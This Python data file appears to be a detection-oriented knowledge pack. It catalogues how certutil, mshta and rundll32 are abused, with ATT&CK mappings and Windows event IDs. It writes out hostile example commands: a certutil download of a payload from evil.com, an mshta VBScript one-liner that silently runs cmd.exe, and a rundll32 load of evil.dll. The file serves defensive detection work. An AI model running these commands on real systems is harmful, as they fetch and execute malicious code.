"""
GhostRoute — LOLBAS Executables Dictionary (certutil.exe, mshta.exe, rundll32.exe)
"""

from __future__ import annotations

from knowledge_packs.lolbas.models import (
    AttackMapping,
    LolbasCommandExample,
    LolbasEntry,
    OSSEMMapping,
    WindowsEventMapping,
)

ENTRIES = {
    "certutil.exe": LolbasEntry(
        name="certutil.exe",
        display_name="CertUtil Utility",
        aliases=["certutil"],
        executable_path="C:\\Windows\\System32\\certutil.exe",
        type="executable",
        supported_platforms=["Windows 10", "Windows 11", "Windows Server"],
        description="Windows command-line utility for managing certificates. Adversaries abuse it to download files or decode base64 payloads.",
        categories=["System Utilities"],
        capabilities=["Download", "Defense Evasion"],
        commands=[
            LolbasCommandExample(
                command="certutil.exe -urlcache -split -f http://evil.com/payload.exe C:\\temp\\payload.exe",
                description="Download a remote payload using certutil urlcache."
            ),
            LolbasCommandExample(
                command="certutil.exe -decode C:\\temp\\encoded.txt C:\\temp\\decoded.exe",
                description="Decode a base64 encoded text file into an executable payload."
            )
        ],
        common_abuse_patterns=[
            "Using urlcache parameter to fetch malicious binary payloads from C2 domains.",
            "Encoding/Decoding base64 payloads to bypass content scanning detection."
        ],
        detection_notes=[
            "Monitor command lines matching certutil -urlcache or certutil -decode.",
            "Sysmon Event ID 1 can be used to track command lines."
        ],
        references=["https://lolbas-project.github.io/lolbas/Binaries/Certutil/"],
        windows_events=[
            WindowsEventMapping(event_ids=["4688", "1"], description="Process Creation logs capturing execution command lines")
        ],
        ossem=OSSEMMapping(
            mapped_fields={
                "Image": "process.path",
                "CommandLine": "process.command_line",
            }
        ),
        attack=AttackMapping(
            techniques=["T1105", "T1140"],
            tactics=["Command and Control", "Defense Evasion"],
            data_source="Process",
            data_component="Process Creation"
        )
    ),
    "mshta.exe": LolbasEntry(
        name="mshta.exe",
        display_name="HTML Application Host",
        aliases=["mshta"],
        executable_path="C:\\Windows\\System32\\mshta.exe",
        type="executable",
        supported_platforms=["Windows 10", "Windows 11", "Windows Server"],
        description="Microsoft HTML Application Host. Abused by adversaries to execute malicious HTML Applications (HTAs), JavaScript, or VBScript scripts.",
        categories=["Web Hosts"],
        capabilities=["Execution", "Defense Evasion"],
        commands=[
            LolbasCommandExample(
                command="mshta.exe vbscript:Close(Execute(\"CreateObject(\"\"WScript.Shell\"\").Run(\"\"cmd.exe\"\",0)\"))",
                description="Execute JavaScript or VBScript directly from the command line using mshta."
            )
        ],
        common_abuse_patterns=[
            "Executing remote HTA files directly from internet domains.",
            "Injecting raw scripts inside command line arguments."
        ],
        detection_notes=[
            "Alert on mshta.exe executing with script protocols (vbscript:, javascript:, http:, https:)."
        ],
        references=["https://lolbas-project.github.io/lolbas/Binaries/Mshta/"],
        windows_events=[
            WindowsEventMapping(event_ids=["4688", "1"], description="Process execution command lines")
        ],
        ossem=OSSEMMapping(
            mapped_fields={
                "Image": "process.path",
                "CommandLine": "process.command_line",
            }
        ),
        attack=AttackMapping(
            techniques=["T1218.005"],
            tactics=["Defense Evasion"],
            data_source="Process",
            data_component="Process Creation"
        )
    ),
    "rundll32.exe": LolbasEntry(
        name="rundll32.exe",
        display_name="Run DLL Utility",
        aliases=["rundll32"],
        executable_path="C:\\Windows\\System32\\rundll32.exe",
        type="executable",
        supported_platforms=["Windows 10", "Windows 11", "Windows Server"],
        description="Runs 16-bit or 32-bit DLLs. Used by adversaries to load malicious libraries and evade detection filters.",
        categories=["System Utilities"],
        capabilities=["Execution"],
        commands=[
            LolbasCommandExample(
                command="rundll32.exe C:\\temp\\evil.dll,EntryPointName",
                description="Execute a specific entrypoint export function within a loaded library DLL."
            )
        ],
        common_abuse_patterns=[
            "Running malware payloads inside temporary folders via rundll32.exe.",
            "Bypassing executable restriction policies."
        ],
        detection_notes=[
            "Look for rundll32 process creation where command line arguments lack standard system exports or load from user paths."
        ],
        references=["https://lolbas-project.github.io/lolbas/Binaries/Rundll32/"],
        windows_events=[
            WindowsEventMapping(event_ids=["4688", "1"], description="Process execution command lines")
        ],
        ossem=OSSEMMapping(
            mapped_fields={
                "Image": "process.path",
                "CommandLine": "process.command_line",
            }
        ),
        attack=AttackMapping(
            techniques=["T1218.011"],
            tactics=["Defense Evasion"],
            data_source="Process",
            data_component="Process Creation"
        )
    )
}
